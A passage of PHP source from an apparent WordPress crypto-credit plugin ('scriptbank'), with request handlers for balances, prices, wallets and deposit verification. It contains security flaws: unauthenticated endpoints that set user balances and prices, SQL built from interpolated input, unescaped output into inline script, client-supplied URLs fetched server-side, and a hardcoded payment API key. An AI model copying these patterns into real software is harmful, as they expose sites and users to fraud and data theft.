				echo json_encode( array('done' => true, 'itemID' => $item->itemID, 'item_string' => $items ) );
				exit;
			}

			if(isset($_GET['get_products_value'])){

				if(! function_exists("wc_get_products")){
					echo json_encode(["error"=>"true", "reason" => "WooCommerce not Installed on this server"]);
					exit;
				}

				$products 		= wc_get_products();
				$totalValue 	= 0;
				$totalProducts 	= 0;
				$totalUnits 	= 0;

				foreach( $products as $product ){
					$totalValue 	= $totalValue + ( $product->get_price() * $product->get_stock_quantity());
					$totalProducts++;
					$totalUnits 	= $totalUnits + $product->get_stock_quantity();
				}

				echo json_encode([
					"totalValue" 	=> $totalValue,
					"success"		=> true,
					"totalProducts"	=> $totalProducts,
					"units"			=> $totalUnits
				]);
				exit;				
			}
			
			if( isset( $_GET['buy_transaction_id'] ) && $user ) {
				update_user_meta( $user->ID, 'buy_cred_transaction_id', esc_attr( $_GET['buy_transaction_id'] ) );
			}
			
			if( isset( $_GET['userSearchID'] ) ){
				$userSearch = esc_attr( $_GET['userSearchID'] );
				$sql = "SELECT * FROM {$wpdb->prefix}users WHERE user_login LIKE '%%{$userSearch}%%'";
				$result = $wpdb->get_row( $sql, ARRAY_A );
				$echo 	= array();
				
				if( $result ){
					$echo['userID'] = $result['ID'];
					$echo['success'] = true;
					$echo['userName'] = $result['user_login'];
					echo json_encode( $echo );
					exit;
				}
				else {
					$echo['error'] = true;
					echo json_encode( $echo );
				}
			}
			
			if( isset( $_GET['prodSearch'] ) ) {
				$products = $this->post_search( esc_attr( $_GET['prodSearch'] ), 'product' );
				
				if( $products ){
					$product_data = array();
					foreach( $products as $product ){
						$product_data[ strval( $product->ID ) ] = $product->post_title;
					}
					echo json_encode( $product_data );
					exit;
				}
				else {
					echo 'NOT FOUND';
					exit;
				}
			}
			
			if( isset( $_GET['site_budget'] ) ){
				$budget = json_decode( str_replace('\&quot;', '"', esc_attr( $_GET['site_budget'] ) ), true );
				
				if( $budget ){
					update_site_option("scriptbank_site_budget", $budget);
					echo json_encode( array( 'budgetSet' => 'TRUE' ) );
					exit;
				}
			}
			
			if( isset( $_GET['logoutUser'] ) && $_GET['logoutUser'] == 'TRUE' ){
				$uploadedNote = get_user_meta( $user->ID, 'current_user_uploaded_note', true );
				
				if( $uploadedNote )
					delete_user_meta( $user->ID, 'current_user_uploaded_note' );
				
				echo json_encode( array('loggedout' => 'true') );				
				wp_logout();
				exit;
			}
			
					
			if( isset( $_GET['businessManagerNote'] ) ){
				$BM_Note = esc_attr( $_GET['businessManagerNote'] );
				$BM_Note = json_decode( $BM_Note );
				$BM_Wallet = get_site_option( 'businessManagerWallet' );

				if( $BM_Note && $BM_Note->noteAddress && $BM_Note->walletID == $BM_Wallet ){
					update_site_option( 'businessManagerNote', json_encode( $BM_Note ) );
					echo json_encode(array('set' => 'true'));
					exit;
				}
			}
			
			if( isset( $_GET['uploadedNote'] ) ){
				update_user_meta( $user->ID, 'current_user_uploaded_note', esc_attr( $_GET['uploadedNote'] ) );
				echo json_encode(array('set' => 'true'));
				exit;
			}
			
			if( isset( $_GET['exValue'] ) ){
				$exPrefs = get_site_option("mycred_pref_buycreds");
				
				if( isset( $_GET['exCred'] ) ) {
					if( $exPrefs['gateway_prefs']['bank']['currency'] != esc_attr( $_GET['exCred'] ) )
						$exPrefs['gateway_prefs']['bank']['currency']	= esc_attr( $_GET['exCred'] );				
				}
				
				
				$exPrefs['gateway_prefs']['bank']['exchange']['scriptbank'] = floatval( $_GET['exValue'] );
				
				update_site_option( "mycred_pref_buycreds", $exPrefs );
				
			}
			
			if( isset( $_GET['check_credit'] ) ){
				$credit = esc_attr( $_GET['check_credit'] );
				if( $credit == 'mycred_default' || $credit == 'sbcrd' ){
					echo json_encode( array( 'success' => 'true' ) );
					exit;
				}
				
				$credit = $this->credit_exists( strtoupper( $credit ) );
				
				if( $credit ){
					echo json_encode( array( 'success' => 'true' ) );
					exit;
				}
				else {
					echo json_encode( array( 'error' => 'true' ) );
					exit;
				}
			}
			
			if( isset( $_GET['search'] ) && isset( $_GET['productID'] ) ) {
				$productID 		= absint(  $_GET['productID'] );
				$search 		= esc_attr( $_GET['search'] );
				
				if( $search  == 'value'){
					$price 		= get_post_meta( $productID, '_regular_price', true );
					echo json_encode( array( 'value' => $price ) );
					exit;
				}
			}
			
			if( isset( $_GET['productID'] ) && isset( $_GET['productValue'] ) ){
				$productID 		= absint(  $_GET['productID'] );
				$sale_value 	= floatval( $_GET['productValue'] );
				
				if( $sale_value ){
					update_post_meta( $productID, '_regular_price', $sale_value );
					echo json_encode( array('done' => 'TRUE') );
					exit;
				}
			}
			
			
			if( isset( $_GET['noteValue'] ) && isset( $_GET['noteType'] ) ) {
				//$mycred = mycred();
				$key 	= strtolower(esc_attr(  $_GET['noteType'] ) );
				
				if( array_key_exists( $key, $site_types ) ){
					//$this->set_users_balance( $user->ID, floatval( $_GET['noteValue'] ), $key );
					update_user_meta( $user->ID, $key . '_balance', floatval( $_GET['noteValue'] ) );
				}
				else if( $key == "SBCRD"){
					//$this->set_users_balance( $user->ID, floatval( $_GET['noteValue'] ) );
					update_user_meta( $user->ID, 'scriptbank_balance', floatval( $_GET['noteValue'] ) );
				}
				
				update_user_meta( $user->ID, 'user_scriptbank_note_type', esc_attr( $_GET['noteType'] ) );
				/* update_user_meta( $user->ID, 'current_block_id', esc_attr( $_GET['noteBlockID'] ) );
				update_user_meta( $user->ID, 'user_scriptbank_note', esc_attr( $_GET['noteAddress'] ) );
				update_user_meta( $user->ID, 'user_scriptbank_wallet', esc_attr( $_GET['noteWallet'] ) ); */
				
				
				echo json_encode(array('set' => 'true', 'balance' => 'updated'));
				exit;
			}
			
			
			
			if( isset( $_GET['noteBlockID'] ) ) {
				update_user_meta( $user->ID, 'current_block_id', esc_attr( $_GET['noteBlockID'] ) );					
			}				
				
			if( isset( $_GET['noteAddress'] ) ) {
				update_user_meta( $user->ID, 'user_scriptbank_note', esc_attr( $_GET['noteAddress'] ) );
			} 
			if( isset( $_GET['noteWallet'] ) ) {
				update_user_meta( $user->ID, 'user_scriptbank_wallet', esc_attr( $_GET['noteWallet'] ) );
			}
			
			
			
			if( isset( $_GET['noteID'] ) ){
				update_user_meta( $user->ID, 'user_scriptbank_ID', esc_attr( $_GET['noteID'] ) );
				echo json_encode(array('set' => 'true'));
				exit;
			}

			
			
			
			if( isset( $_GET['budgetID'] ) ){
				$result = $this->get_block( esc_attr( $_GET['budgetID'], 'budgetID' ) );
				
				if( $result && is_array( $result ) && isset( $result['blockID'] ) ){
					echo json_encode( $result );
					exit;
				}
				else {
					echo json_encode( array( 'error' => 'NO BLOCK FOUND ASSOCIATED WITH ' . $_GET['budgetID']  ) );
					exit;
				}
			}
			
			if( isset( $_GET['productBlockID'] ) ){
				$result = $this->get_block( esc_attr( $_GET['productBlockID'], 'productID' ) );
				
				if( $result && is_array( $result ) && isset( $result['blockID'] ) ){
					echo json_encode( $result );
					exit;
				}
				else {
					echo json_encode( array( 'error' => 'NO BLOCK FOUND ASSOCIATED WITH ' . $_GET['productBlockID']  ) );
					exit;
				}
			}
			
			if( isset( $_GET['walletHASH'] ) ){
				$result = $this->get_block( esc_attr( $_GET['walletHASH'], 'walletID' ) );
				
				if( $result && is_array( $result ) && isset( $result['blockID'] ) ){
					echo json_encode( $result );
					exit;
				}
				else {
					echo json_encode( array( 'error' => 'NO BLOCK FOUND ASSOCIATED WITH ' . $_GET['walletHASH']  ) );
					exit;
				}
			}
			
			
		}
		
		public function get_block( $block_id, $type = 'blockID', $table = "block", $strict = "equal", $keys = array(), $blockData = false ){
			
			global $wpdb;
				
			if( $table == "block" ){
				$table = "scriptTransactions";
				$defaultID 	= "blockID";
			}		
			else if( $table == "budget" ){
				$table = "scriptBudgets";
				$defaultID 	= "budgetID";
			}	
			else if( $table == "exchange" ){
				$table = "scriptExchanges";
				$defaultID 	= "exchangeID";
			}
			else if( $table == "product" ){
				$table = "productStore";
				$defaultID 	= "productID";
			}		
			else if( $table == "agreement" ){
				$table = "scriptAgreements";
				$defaultID 	= "agreeID";
			}		
			else if( $table == "adverts" ){
				$table = "scriptAdvert";
				$defaultID 	= "advertID";
			}
			if( ! $blockData ){
				$blockData		= get_site_option( $table );
			}
			$walletID = explode( '/', ltrim( parse_url( $_SERVER['REQUEST_URI'], PHP_URL_PATH ), '/' ) )[0];
			$blocks 		= get_site_option("scriptbank_block_data");
			
			if( ( ! empty( $walletID ) && strlen( $walletID ) == 44 ) || $blockData ){
				if( ! $blockData )
					$blockData 	= (array) get_site_option( $walletID );
							
				if( ! empty( $blockData )  && $blockData['map'] ){
					$map 	= $blockData['map'];
					$block 	= array();
					switch( $type ){
						case "blockID":
							$block = get_site_option( $block_id );
						break;
						default:
							$check = $map[ $type ];
							
							if( $check ){
								
								if( is_string( $check ) )
									$check = (array) @json_decode( $check );
								
								$key = false;
								if( is_array( $check ) )
									$key 	= array_keys( $check, $block_id );
								
								if( is_array( $key ) ){
									$block_ids = $map[$defaultID];
									
									if( $block_ids && is_string( $block_ids ) )
										$block_ids = (array) @json_decode( $block_ids );
									
									foreach( $key as $key ){
										$block_id = $block_ids[ $key ];									
										array_push( $block , get_site_option( $block_id ));
									}
									
									if( count( $block ) == 1 )
										$block = $block[0];
								}
							}					
					}
					
					if( count( array_keys( $block ) ) > 0 )
						return $block;
					
					elseif( count( $keys ) > 0 ){
						if( ! $this->count )
							$this->count = 0;
						
						$key 			= $keys[ $this->count ];						
						$blockData 		= get_site_option( $key );
						
						if( ! empty( $blockData ) && $blockData['map'] ){
							$this->count++;
							return $this->get_block( $block_id, $type, $table, $strict, $keys, $blockData );
						}
						
						for( $x = $this->count; $x < count( $key ); $x++ ){
							$key 			= $keys[ $x ];
							$blockData 		= get_site_option( $key );
							
							if( ! empty( $blockData ) && $blockData['map'] ) break;
						}
						
						$this->count = $x;
						return $this->get_block( $block_id, $type, $table, $strict, $keys, $blockData );
						
					}
				} else {
					$site_data = (array) get_site_option("scriptbank_site_data");
					
					if($site_data[$block_id]){
						$keys = (array) $site_data[$block_id];
						
						foreach( $keys as $key ){
							$blockData = (array) get_site_option( $key );
							
							if( ! empty( $blockData ) && $blockData['map'] ) break;
						}
						if( ! $this->count_times )
							$this->count_times = 0;
					
						$this->count_times++;
						
						
						if( $this->count_times < 5 )
							return $this->get_block( $block_id, $type, $table, $strict, $keys, $blockData );
					}
				} 
			} else {
				$site_data = (array) get_site_option("scriptbank_site_data");
					
				if($site_data[$block_id]){
					$site_keys = (array) $site_data[$block_id];
						
					foreach( $site_keys as $key ){
						$blockData = (array) get_site_option( $key );
							
						if( ! empty( $blockData ) && $blockData['map'] ) break;
					}
					
					if( ! $this->count_times )
						$this->count_times = 0;
					
					$this->count_times++;
										
					if( $this->count_times < 5 )
						return $this->get_block( $block_id, $type, $table, $strict, $keys, $blockData );
				} else {
					$site_table = (array) get_site_option( $table );
					
					if( $site_table ){
						//returns an array which maps the whole content by types eg exchangeID
						//for exchange market data
						$map 		= (array) $site_table["map"];
						//this will return an array of ids under this type of data.
						$types 		= (array) $map[ $type ];
						
						//we can now get a key which can be traceable to the default type id.
						$key  		= array_search($block_id, $types );
						
						if( $key ){
							//we need to get the default type id now so we switch the table.
							$data_ids 	= (array) $map[ $defaultID ];
							
							$data_id 	= $data_ids[ $key ];
							
							//search for the data on the database.
							$data 		= (array) get_site_option( $data_id );
							
							return $data;
						} else {
							return false;
						}						
					} 
				}
			}			
			
			$table = $wpdb->prefix . $table;
			
			if( $type == 'blockID' ) {
			
				$query = "SELECT * FROM {$table} WHERE blockID = '{$block_id}'";
				
			}
			else if( $type == 'budgetID' ) {
				$query = "SELECT * FROM {$table} WHERE budgetID = '{$block_id}'";
			}
			else if( $type == 'productID' && strpos( $table, "scriptTransactions" ) ) {
				$query = "SELECT * FROM {$table} WHERE productBlockID = '{$block_id}'";
			}
			else if( $type == 'walletID' ) {
				$query = "SELECT * FROM {$table} WHERE waletHASH = '{$block_id}'";
			}
			else if( $type == 'exchangeID' && strpos( $table, "scriptTransactions" )  ) {	
				$query = "SELECT * FROM {$table} WHERE exBlockID = '{$block_id}'";
			}
			else if( $type == "exchangeID"  && strpos( $table, "scriptExchanges" ) ) {
				$query = "SELECT * FROM {$table} WHERE exchangeID = '{$block_id}'";
			}
			else if( $type == "productID"  && strpos( $table, "productStore" ) ) {
				$query = "SELECT * FROM {$table} WHERE productID = '{$block_id}'";
			}
			else if( $type == "agreeID"  && strpos( $table, "scriptAgreements" ) ) {
				$query = "SELECT * FROM {$table} WHERE agreeID = '{$block_id}'";
			}
			else if( $type == "advertID"  && strpos( $table, "scriptAdvert" ) ) {
				$query = "SELECT * FROM {$table} WHERE advertID = '{$block_id}'";
			} else {
				$query = "SELECT * FROM {$table} WHERE {$type} = '{$block_id}'";
			}
			
			if( count( $keys ) > 0 ){
				$keys = implode(",", $keys );
				$query .= " AND {$type} IN({$keys})";
			}
			
			$result = $wpdb->get_row( $query, ARRAY_A );
			
			return $result;
					
			/* $data 		= unserialize( get_site_option( $table ) );
			$IDs		= $data[ $type ];
			$result = array();
									
			if( is_array( $IDs ) ) {
				
				if( $strict == "equal" || ! is_numeric( $block_id ) )
					$key 		= array_keys( $IDs, $block_id );

				else if( is_numeric( $block_id ) ){
					$key 		= array_filter( $IDs, function( $ID ){
						if( $strict == "greater" && $ID > $block_id )
							return $ID;
						
						else if( $strict == "lesser" && $ID < $block_id )
							return $ID;
						
						else if( $strict == "equal" && $ID == $block_id )
							return $ID;
					});
				}
							
				if( count( $key ) > 0 ){
					if( empty( $keys ) )
						$keys 		= array_keys( $data );
					
					$return = array();
					foreach( $key as $key ){
						foreach( $keys as $data_id ){
							$datas = (array) $data[ $data_id ];
							$result[ $data_id ]	= $datas[ $key ];
						}
						array_push( $return, $result );
						$result = array();
					}
				}
			}
					
			return $return; */
					
		}
		
		public function recieve_data(){
			
				
			global $wpdb;
			//this shows the data we are recieving is a Scriptbank Block. The Central Server Does not need to verify any data, he just need to share the data to severlet

			if( isset($_GET['scriptbillPing'])){
				$manager_id = $this->get_site_business_manager_id();
				echo json_encode([
					"isScriptbillServer"	=> true,
					"registeredWalletID"	=> get_user_meta($manager_id, 'user_scriptbank_wallet', true)

				]);
				exit;
			}
			
			
			//$this->configure_scriptbank_credit();

			if( isset( $_GET['registeredWalletID'])){
				$new_note = $this->default_note;
				$walletID 	= $_GET['registeredWalletID'];

				if( ! $walletID || strlen($walletID) < 12 ) {
					wp_safe_redirect($_SERVER['HTTP_HOST']);
					exit;
				}
				$serverCred = get_site_option('site_credit_abbr') ? get_site_option('site_credit_abbr') : 'SBCRD';
				$refCode 		= $_REQUEST['script_ref'];

				if( ! $refCode ){
					$refCode 		= get_user_meta(1, 'user_scriptbank_wallet', true);

					if( $refCode ){
						$refCode 	= substr($refCode, 0, 12);
					}
				}
				
				$new_note['noteType'] 	= $serverCred;
				$new_note['noteServer'] = $_SERVER['SERVER_NAME'];
				
					
				$bm_note = get_site_option('businessManagerNote');
					
				if( self::$isBusinessManagerNote && ! $bm_note ){
					$new_note['noteType'] = 'SBCRD';
					
					if( get_site_option('businessManagerWallet') ){
						$new_note['walletID'] = get_site_option('businessManagerWallet');
						update_site_option('businessManagerNote', json_encode( $new_note ));
						update_user_meta( $user_id, 'user_scriptbank_wallet', $new_note['walletID'] );
						$this->set_site_business_manager_id( $user_id );
					}
					
				}
					
				if( $bm_note ){
					$new_note['BMKey'] = $bm_note['noteAddress'];
				}
				?>
				<script type="text/javascript" src="<?php echo plugins_url( 'scriptbank/js/crypto-js.js' ); ?>"></script>
				<script type="text/javascript" src="<?php echo plugins_url( 'scriptbank/js/scriptbank.js' ); ?>"></script>
				<script type="text/javascript">
				<?php $content .= '\n running the scriptbank javascript'; ?>
				console.log('creating new Scriptbank Note!!!!"');
				//alert("Is Creating a Note!!!")
				Scriptbill.walletID        	= "<?php echo $walletID ?>";	 
				Scriptbill.password   	= localStorage.user_input;
				Scriptbill.key 		= localStorage.key;
				var currencyCodes = ["AED", "AFN", "ALL", "AMD", "ANG", "AOA", "ARS", "AUD", "AWG", "AZN", "BAM", "BBD", "BDT", "BGN", "BHD", "BIF", "BMD", "BND", "BOB", "BOV", "BRL", "BSD", "BTN", "BWP", "BYR", "BZD", "CAD", "CDF", "CHE", "CHF", "CHW", "CLF", "CLP", "CNY", "COP", "COU", "CRC", "CUC", "CUP", "CVE", "CZK", "DJF", "DKK", "DOP", "DZD", "EGP", "ERN", "ETB", "EUR", "FJD", "FKP", "GBP", "GEL", "GHS", "GIP", "GMD", "GNF", "GTQ", "GYD", "HKD", "HNL", "HRK", "HTG", "HUF", "IDR", "ILS", "INR", "IQD", "IRR", "ISK", "JMD", "JOD", "JPY", "KES", "KGS", "KHR", "KMF", "KPW", "KRW", "KWD", "KYD", "KZT", "LAK", "LBP", "LKR", "LRD", "LSL", "LTL", "LVL", "LYD", "MAD", "MDL", "MGA", "MKD", "MMK", "MNT", "MOP", "MRO", "MUR", "MVR", "MWK", "MXN", "MXV", "MYR", "MZN", "NAD", "NGN", "NIO", "NOK", "NPR", "NZD", "OMR", "PAB", "PEN", "PGK", "PHP", "PKR", "PLN", "PYG", "QAR", "RON", "RSD", "RUB", "RWF", "SAR", "SBD", "SCR", "SDG", "SEK", "SGD", "SHP", "SLL", "SOS", "SRD", "SSP", "STD", "SYP", "SZL", "THB", "TJS", "TMT", "TND", "TOP", "TRY", "TTD", "TWD", "TZS", "UAH", "UGX", "USD", "USN", "USS", "UYI", "UYU", "UZS", "VEF", "VND", "VUV", "WST", "XAF", "XAG", "XAU", "XBA", "XBB", "XBC", "XBD", "XCD", "XDR", "XFU", "XOF", "XPD", "XPF", "XPT", "XTS", "XXX", "YER", "ZAR", "ZMW"];
				if( localStorage.currency && currencyCodes.includes( localStorage.currency.toUpperCase() ) )
					Scriptbill.defaultScriptbill.noteType = localStorage.currency.toUpperCase() + "CRD";
				
				else 
					Scriptbill.defaultScriptbill.noteType = "NGNCRD";
				
				let refCode = "<?php echo $refCode ?>";
				
				if( ! refCode && localStorage.scriptbank_referer ){
					refCode = localStorage.scriptbank_referer;
				}
				
				if( ! refCode || refCode.length < 10 )
					Scriptbill.defaultScriptbill.referee 	= prompt("Please enter a ten digit referer code", local.site_referer_code ? local.site_referer_code : "");
				
				else 
					Scriptbill.defaultScriptbill.referee = refCode;
				
				alert("Creating Scriptbank Account. Please Wait Until Your Note is Downloaded Automatically");
				Scriptbill.createNewScriptbillWallet().then( async create =>{
					delete localStorage.user_input;
					delete localStorage.key;
					console.log(JSON.stringify( create ));
					if( create && create.note ){
						await Scriptbill.createAlert("Created Scriptbank Credit. Note Address: " + create.note.noteAddress );
					} else {
						await Scriptbill.createAlert("Your Scriptbank Account Could Not Be Created Automatically. Please Send an Email to scriptbank using admin@sharklasers.com");
					}

					location.href = location.origin;
				});
				console.log( 'default Scriptbank ' + JSON.stringify( Scriptbill.defaultScriptbill ) );
				</script>
				<?php
				exit;
			}
			
			if( isset( $_GET['deleteKey'] ) ){
				error_reporting(0);
				$key =  $_GET['deleteKey'];
				$trans = get_site_transient( $key );
				
				if( $trans ){
					delete_site_transient( $key );
					echo json_encode( array('recieved' => 'true', 'deleted' => 'true' ) );
				} else {
					echo json_encode( array('recieved' => 'true', 'deleted' => 'false' ) );
				}
				
				exit;
			}

			if( isset( $_GET['script_ref'] ) || isset( $_COOKIE['script_ref'] ) ){
				error_reporting(0);
				$refCode = $_GET['script_ref'];
				
				if( ! $refCode )
					$refCode = $_COOKIE['script_ref'];
				
				$len 	= strlen( $refCode );
				
				if( $len >= 10 &&  ! isset( $_COOKIE['script_ref'] ) ){
					setcookie('script_ref', $refCode, strtotime("+ 3 days"));
				}
			}
						
			if( isset( $_GET['blockData'] ) || isset( $_POST['blockData'] ) ) {
				error_reporting(0);
				
				$urlPath 		= parse_url( $_SERVER['REQUEST_URI'], PHP_URL_PATH );
				$urlPath 		= ltrim( $urlPath, "/" );
				$dir 			= ABSPATH . "blockData/";
				
				if( ! is_dir( $dir ) )
					mkdir( $dir );
				
				if( $urlPath && strlen( $urlPath ) == 44 ){
					$dir 		.= $urlPath;
					
					if( ! is_dir( $dir ))
						mkdir( $dir );
				}				
				
				if( isset( $_GET['blockData'] ) )
					$blockData 		=  $_GET['blockData'];
				else if( isset( $_POST['blockData'] ) )
					$blockData 		= $_POST['blockData'];
				
				if( isset( $_GET['agreeData'] ) )
					$agreeData 		=  $_GET['agreeData'];
				else if( isset( $_POST['agreeData'] ) )
					$agreeData 		= $_POST['agreeData'];
				
				if( isset( $_GET['noteAgree'] ) )
					$noteAgree 		=  $_GET['noteAgree'];
				else if( isset( $_POST['noteAgree'] ) )
					$noteAgree 		= $_POST['noteAgree'];
				
				if( isset( $_GET['repData'] ) )
					$repData 		=  $_GET['repData'];
				else if( isset( $_POST['repData'] ) )
					$repData 		= $_POST['repData'];
				
				if( isset( $_GET['exchangeData'] ) )
					$exchangeData 		=  $_GET['exchangeData'];
				else if( isset( $_POST['exchangeData'] ) )
					$exchangeData		= $_POST['exchangeData'];				
				
				
				//echo $blockData;
				$streamKey 			= isset( $_GET['streamKey'] ) ? $_GET['streamKey'] : (isset( $_POST['streamKey'] ) ? $_POST['streamKey'] : "");
				
				if( ! isset( $streamKey ) || empty( $streamKey ) ){
					echo json_encode( array('recieved' => 'false', 'data' => 'no Stream Key' ) );
					exit;
				} else {
					$num 			= (int) isset( $_GET['num'] ) ? $_GET['num'] : (isset( $_POST['num'] ) ? $_POST['num'] : "");
					
					$blockDatas 		= (string) get_site_transient($streamKey);
					$lastNum	 		= (int) get_site_transient($streamKey . '_num');
					
					
								
					if( $blockDatas ){
						if( $num > 0 && ( $lastNum + 1 ) != $num && $blockData != "STOP" ){
							echo json_encode( array( 'recieved' => 'false', 'data' => $blockDatas, 'num' => ( $lastNum + 1 ), 'lastNum' => $num, 'key' => $streamKey ));
							exit;
						}
						if( $blockData != "TRUE" && $blockData != "STOP" ){					
							$blockDatas 	.= $blockData;
							set_site_transient( $streamKey, $blockDatas, strtotime("+ 1 hours") - time() );
							set_site_transient( $streamKey . '_num', $num, strtotime("+ 1 hours") - time());
							echo json_encode( array('recieved' => 'true', 'data' => $blockDatas, "key" => $streamKey) );
							exit;
						} 
						$data = str_replace('\\', '', $blockDatas );
						$block = @json_decode( @base64_decode( $data ), true );					
						
						if( $agreeData && ! $noteAgree ){
							$data = str_replace('\\', '', $agreeData );
							$agreement = json_decode( $data, true );			
							$block['agreement']	 = $agreement;
							$blockDatas 	= json_encode( $block );
							set_site_transient( $streamKey, $blockDatas, strtotime("+ 1 hours") - time() );
							if( $blockData != "STOP"){
								echo json_encode( array('recieved' => 'true', 'data' => $blockDatas ) );
								exit;
							}
						} 
						elseif( $agreeData && $noteAgree ){
							$data = str_replace('\\', '', $agreeData );
							$agreement = json_decode( $data, true );
							if( ! $block['agreements'] ||  ! is_array( $block['agreements'] ) )
								$block['agreements'] = array();				
							
							if( $agreement['agreeID'] ) 
								$block['agreements'][$agreement['agreeID']]	 = $agreement;
							
							$blockDatas 	= json_encode( $block );
							set_site_transient( $streamKey, $blockDatas, strtotime("+ 1 hours") - time() );
							if( $blockData != "STOP"){
								echo json_encode( array('recieved' => 'true', 'data' => $blockDatas ) );
								exit;
							}
						}
						elseif( $exchangeData ){
							$data = str_replace('\\', '', $exchangeData );
							$agreement = json_decode( $data, true );
							$block['exchangeNote']	 = $agreement;
							$blockDatas 	= json_encode( $block );
							set_site_transient( $streamKey, $blockDatas, strtotime("+ 1 hours") - time() );
							if( $blockData != "STOP"){
								echo json_encode( array('recieved' => 'true', 'data' => $blockDatas ) );
								exit;
							}
						}
						elseif( $repData ){
							
							if( $repData != "EMPTY RECIPIENT" )
								$block['recipient']	 	= $repData;
							
							else 
								$block['recipient'] 	= "";
							$blockDatas 	= json_encode( $block );
							set_site_transient( $streamKey, $blockDatas, strtotime("+ 1 hours") - time() );
							if( $blockData != "STOP"){
								echo json_encode( array('recieved' => 'true', 'data' => $blockDatas ) );	
								exit;
							}
						} 
						
						if( is_array( $block ) ){
							
							if( isset( $block['noteTotal'] ) ){
								unset( $block['noteTotal'] );
							}
							if( $block['noteServer'] ){
								$servers 	=  (array) get_site_option("scriptbank_servers");
								
								if( ! count( $servers ) ){
									$servers 		= array("https://ssic.ng", "https://nexapay.com.ng");
								}
								
								if( ! in_array( $block['noteServer'], $servers ) ){
									array_push( $servers, $block['noteServer'] );
								}
								
								update_site_option( "scriptbank_servers",  $servers );
							}
							$block['IP'] = $_SERVER['REMOTE_ADDR'];
							$block['PORT'] = $_SERVER['REMOTE_PORT'];
							//unset( $block['exformerBlockID'] );
							unset( $block['insertID'] );
							$this->current_block = $block;
							//test for the block data.
							$block_data = $this->get_block( $block['blockID'] );
							
							
							if( $block['transType'] == "EXCHANGE" ){
								$siteCredit 	= get_site_option("site_credit_abbr");
								
								if( ! empty( $siteCredit ) && $block['noteType'] == $siteCredit && $siteCredit != "SBCRD" && $block['sellCredit'] == $block['noteType'] ){
									
								}
								
							}
											
							if( ! $block_data || true/*Revisit: check for changes in non-sensitive data */ ) {
								
								//before saving check the block for deposit transaction from this server.
								$createAgreeReq = false;
								if( $block['transType'] == "DEPOSIT" && $block['agreement'] && $block['agreement']['depositInstance'] ){
									$nonceTable = (array) get_site_option('scriptbank_trans_nonce');
									//var_dump($nonceTable);
									if( $nonceTable[ $block['agreement']['depositInstance'] ] ){
										$checker 	= password_verify( $block['agreement']['depositInstance'], $nonceTable[ $block['agreement']['depositInstance'] ] );
										
										if( ! $checker ){
											$serverKey 		= ( isset( $_GET['serverKey'] ) ? $_GET['serverKey'] : false );
											delete_site_transient($streamKey);
											$return = $this->save_block( $serverKey ? $serverKey : $streamKey );
											echo json_encode( array('recieved' => 'true', 'saved' => 'false', 'block' => $block, 'returned' => 'deposit transaction fraudulent', 'data' => $blockData ) );
											exit;
										}
										
										
										if( $block['agreement']['depositInstanceKey'] ){
											//the instance key without server 
											if( $block['agreement']['depositServer'] ){
												if( ( ! $block['agreement']['depositRequestType'] || $block['agreement']['depositRequestType'] == "GET" ) ){
													if( ! $block['agreement']['depositBody'] ){
														$verify = wp_remote_get( rtrim( $block['agreement']['depositServer'], '/' ) . '/' .$block['agreement']['depositInstanceKey']  );
													} else {
														$body 		= (array) $block['agreement']['depositBody'];
														$verify 	= wp_remote_get( $block['agreement']['depositServer'], $body );
													}
													//var_dump($verify);
													if( is_wp_error( $verify ) || ! $verify['data'] || $verify['data']['transaction_status'] != "success" ){
														$serverKey 		= ( isset( $_GET['serverKey'] ) ? $_GET['serverKey'] : false );
														delete_site_transient($streamKey);
														$return = $this->save_block( $serverKey ? $serverKey : $streamKey );
														echo json_encode( array('recieved' => 'true', 'saved' => 'false', 'block' => $block, 'returned' => 'deposit transaction fraudulent', 'data' => $blockData ) );
														exit;
													} 
													
												} else {
													if( ! $block['agreement']['depositBody'] ){
														$verify = wp_remote_post( rtrim( $block['agreement']['depositServer'], '/' ) . '/' .$block['agreement']['depositInstanceKey']  );
													} else {
														$body 		= (array) $block['agreement']['depositBody'];
														$verify 	= wp_remote_post( $block['agreement']['depositServer'], $body );
													}

													if( is_wp_error( $verify ) || ! $verify['data'] || $verify['data']['transaction_status'] != "success" ){
														$serverKey 		= ( isset( $_GET['serverKey'] ) ? $_GET['serverKey'] : false );
														delete_site_transient($streamKey);
														$return = $this->save_block( $serverKey ? $serverKey : $streamKey );
														echo json_encode( array('recieved' => 'true', 'saved' => 'false', 'block' => $block, 'returned' => 'deposit transaction fraudulent', 'data' => $blockData ) );
														exit;
													}
												}											
												
											} else {
												//without server.
												$instanceKeys = (array) get_site_option('deposit_instance_keys');
												
												if( ! in_array( $block['agreement']['depositInstanceKey'], $instanceKeys ) ){
													$serverKey 		= ( isset( $_GET['serverKey'] ) ? $_GET['serverKey'] : false );
													delete_site_transient($streamKey);
													$return = $this->save_block( $serverKey ? $serverKey : $streamKey );
													echo json_encode( array('recieved' => 'true', 'saved' => 'false', 'block' => $block, 'returned' => 'deposit transaction fraudulent', 'data' => $blockData ) );
													exit;
												}
											}
											
											if( $block['agreement']['agreeID'] && $verify['data']['transaction_status'] == "success" ){
												//check if the block agreements contain the new agreement.
												if( $block['agreements'] && $block['agreements'][ $block['agreement']['agreeID'] ] ){
													//unset( $block['agreements'][ $block['agreement']['agreeID'] ] );
													$createAgreeReq = true;
												}
											}
										}
									}
								}
								else if( $block['transType'] == "WITHDRAW" && $block['isExchangeMarketMining'] == 1 && $block['noteType'] == "NGNCRD"){
									$account = $block['withdrawAccount'];
									$user_agent = isset( $_GET['user_agent'] ) ? $_GET['user_agent'] : 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36';
									
									if( gettype( $account ) == "array" && $account['bankName'] && $account['accountNumber'] && $account['accountName']){
										$headers = array(
											'Content-Type' => 'application/json',
											'Authorization' => 'Bearer sk_50d5008de833b42626cfc49f0b20b7914756607e'
										);
										$url 	= 'https://api-d.squadco.com/payout/account/lookup';
										$body 	= json_encode( 
											array(
												'bank_code' => array_search( $account['bankName'], $banks ),
												'account_number' => $account['accountNumber']
											)
										);
										$args = array(
											'headers' => $headers,
											'method' 	=> 'POST',
											'body'	=> $body,
											'user-agent' => $user_agent,
											'timeout' 	=> 45
										);
										
										$response = wp_remote_post( $url, $args );
										
										if( ! is_wp_error( $response ) ){
											$data 	= json_decode( $response['body'] );
											$nonce  = wp_create_nonce('scriptbank_account');
											$data['nonce'] = $nonce;
											$option 		= (array) get_site_option('scriptbank_bank_data');
											
											if( $data['data'] && $data['data']['account_name'] == $account['accountName']){
